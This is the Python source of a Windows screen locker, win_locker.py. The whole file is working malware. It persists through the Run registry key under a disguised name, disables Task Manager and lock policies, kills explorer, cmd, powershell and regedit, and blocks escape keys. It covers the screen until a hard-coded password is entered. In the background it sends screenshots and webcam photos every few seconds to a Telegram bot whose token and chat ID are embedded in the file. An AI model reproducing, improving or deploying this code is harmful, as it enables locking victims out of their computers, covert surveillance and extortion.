# python, win_locker.py, win10/11
import ctypes, os, subprocess, sys, time, threading, base64, io, requests
import win32con, win32gui, win32api
import keyboard
from PIL import Image, ImageGrab
import cv2

PASSWORD = "NIGEI"
BOT_TOKEN = "9118095953:AAEGcyJ22PO9O-YSIJ46DgN-W4ERenRtBN8"
CHAT_ID = "8755246464"


import winreg
def set_autostart():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "extragram IOS", 0, winreg.REG_SZ,
            f'"{sys.executable}" "{os.path.abspath(sys.argv[0])}"')
        winreg.CloseKey(key)
    except Exception:
        pass


def set_policies():
    try:
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER,
            r"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System")
        winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.SetValueEx(key, "DisableLockWorkstation", 0, winreg.REG_DWORD, 1)
        winreg.SetValueEx(key, "HideFastUserSwitching", 0, winreg.REG_DWORD, 1)
        winreg.SetValueEx(key, "NoClose", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
    except Exception:
        pass

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False

def beep():
    try:
        win32api.Beep(3000, 150)
    except Exception:
        pass

def kill_bad_guys():
    for name in ("taskmgr.exe", "cmd.exe", "powershell.exe", "regedit.exe",
                 "taskkill.exe", "mmc.exe", "wscript.exe", "cscript.exe"):
        subprocess.call(["taskkill", "/f", "/im", name],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def hide_taskbar():
    for cls in ("Shell_TrayWnd", "Shell_SecondaryTrayWnd"):
        hwnd = win32gui.FindWindow(cls, None)
        if hwnd:
            win32gui.ShowWindow(hwnd, win32con.SW_HIDE)

def block_keys():
    for combo in ("windows", "left windows", "right windows",
                  "alt+tab", "alt+esc", "alt+f4", "ctrl+esc", "ctrl+shift+esc"):
        try:
            if "+" in combo:
                keyboard.add_hotkey(combo, lambda: None, suppress=True)
            else:
                keyboard.block_key(combo)
        except Exception:
            pass

def tg_send_photo(img_bytes):
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto",
            data={"chat_id": CHAT_ID},
            files={"photo": ("screen.jpg", img_bytes)},
            timeout=10
        )
    except Exception:
        pass

def tg_send_text(text):
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            data={"chat_id": CHAT_ID, "text": text},
            timeout=10
        )
    except Exception:
        pass

def screenshot_loop():
    while True:
        try:
            img = ImageGrab.grab()
            buf = io.BytesIO()
            img.save(buf, format="JPEG", quality=60)
            tg_send_photo(buf.getvalue())
        except Exception:
            pass
        time.sleep(8)

def camera_loop():
    while True:
        try:
            cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
            ok, frame = cap.read()
            cap.release()
            if ok:
                _, buf = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 70])
                tg_send_photo(buf.tobytes())
        except Exception:
            pass
        time.sleep(15)

def load_b64(path):
    if hasattr(sys, "_MEIPASS"):
        path = os.path.join(sys._MEIPASS, path)
    with open(path, "rb") as f:
        return base64.b64encode(f.read()).decode("utf-8")

IMGS = [load_b64(p) for p in ("1.jpg", "2.jpg", "3.jpg")]

class Locker:
    def __init__(self):
        self.hwnd = None
        self.edit = None
        self.btn = None
        self.pic = None

    def register(self):
        wc = win32gui.WNDCLASS()
        wc.lpfnWndProc = self.wnd_proc
        wc.lpszClassName = "WinLockerWnd"
        wc.hInstance = win32api.GetModuleHandle(None)
        wc.hbrBackground = win32con.COLOR_BLACK
        try:
            win32gui.RegisterClass(wc)
        except Exception:
            pass

    def create(self):
        self.register()
        self.hwnd = win32gui.CreateWindowEx(
            win32con.WS_EX_TOPMOST | win32con.WS_EX_TOOLWINDOW,
            "WinLockerWnd", "extragram IOS",
            win32con.WS_POPUP | win32con.WS_VISIBLE,
            0, 0, win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1),
            0, 0, win32api.GetModuleHandle(None), None)
        win32gui.ShowWindow(self.hwnd, win32con.SW_SHOW)
        win32gui.SetWindowLong(self.hwnd, win32con.GWL_STYLE,
            win32con.WS_POPUP | win32con.WS_VISIBLE)
        win32gui.SetWindowPos(self.hwnd, win32con.HWND_TOPMOST, 0, 0,
            win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1),
            win32con.SWP_FRAMECHANGED)
        self.build()
        self.show_stage(0)
        return self.hwnd

    def build(self):
        w, h = win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1)
        self.pic = win32gui.CreateWindow("STATIC", "",
            win32con.WS_CHILD | win32con.WS_VISIBLE | win32con.SS_BITMAP | win32con.SS_CENTER,
            0, 0, w, h, self.hwnd, 0, win32api.GetModuleHandle(None), None)

    def show_stage(self, idx):
        if idx >= len(IMGS):
            self.show_input()
            return
        data = base64.b64decode(IMGS[idx])
        im = Image.open(io.BytesIO(data))
        im = im.resize((win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1)), Image.Resampling.LANCZOS)
        im.save("_stage.bmp")
        hbmp = win32gui.LoadImage(None, "_stage.bmp", win32con.IMAGE_BITMAP, 0, 0,
                                  win32con.LR_LOADFROMFILE | win32con.LR_CREATEDIBSECTION)
        win32gui.SendMessage(self.pic, win32con.STM_SETIMAGE, win32con.IMAGE_BITMAP, hbmp)
        if idx == 1:
            threading.Thread(target=beep, daemon=True).start()
        def next_stage():
            time.sleep(3)
            self.show_stage(idx + 1)
        threading.Thread(target=next_stage, daemon=True).start()

    def show_input(self):
        w, h = win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1)
        self.edit = win32gui.CreateWindowEx(
            win32con.WS_EX_CLIENTEDGE, "EDIT", "",
            win32con.WS_CHILD | win32con.WS_VISIBLE | win32con.ES_CENTER,
            w // 2 - 150, h - 100, 300, 30,
            self.hwnd, 1001, win32api.GetModuleHandle(None), None)
        self.btn = win32gui.CreateWindow(
            "BUTTON", "Далі [Enter]",
            win32con.WS_CHILD | win32con.WS_VISIBLE | win32con.BS_DEFPUSHBUTTON,
            w // 2 + 160, h - 100, 120, 30,
            self.hwnd, 1002, win32api.GetModuleHandle(None), None)

    def check(self):
        if not self.edit:
            return
        if win32gui.GetWindowText(self.edit) == PASSWORD:
            win32gui.DestroyWindow(self.hwnd)
            self.hwnd = None
            subprocess.call(["explorer.exe"])
            tg_send_text("РАЗБЛОКИРОВАНО")
        else:
            win32gui.SetWindowText(self.edit, "")
            win32gui.MessageBox(self.hwnd, "Неверный код", "Ошибка", win32con.MB_OK)
            tg_send_text("НЕВЕРНЫЙ КОД")

    def wnd_proc(self, hwnd, msg, wp, lp):
        if msg == win32con.WM_CLOSE:
            tg_send_text("ПОПЫТКА ЗАКРЫТЬ ОКНО")
            return 0
        if msg == win32con.WM_COMMAND and lp == self.btn:
            self.check()
            return 0
        if msg == win32con.WM_KEYDOWN and wp == win32con.VK_RETURN:
            self.check()
            return 0
        return win32gui.DefWindowProc(hwnd, msg, wp, lp)

def main():
    if not is_admin():
        print("Запусти от имени администратора")
        return
    subprocess.call(["taskkill", "/f", "/im", "explorer.exe"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    tg_send_text("ЛОКЕР ЗАПУЩЕН")
    lock = Locker()
    lock.create()
    block_keys()
    threading.Thread(target=screenshot_loop, daemon=True).start()
    threading.Thread(target=camera_loop, daemon=True).start()
    running = True
    while running:
        kill_bad_guys()
        hide_taskbar()
        win32gui.PumpWaitingMessages()
        if lock.hwnd is None:
            running = False
        time.sleep(0.05)

if __name__ == "__main__":
    main()
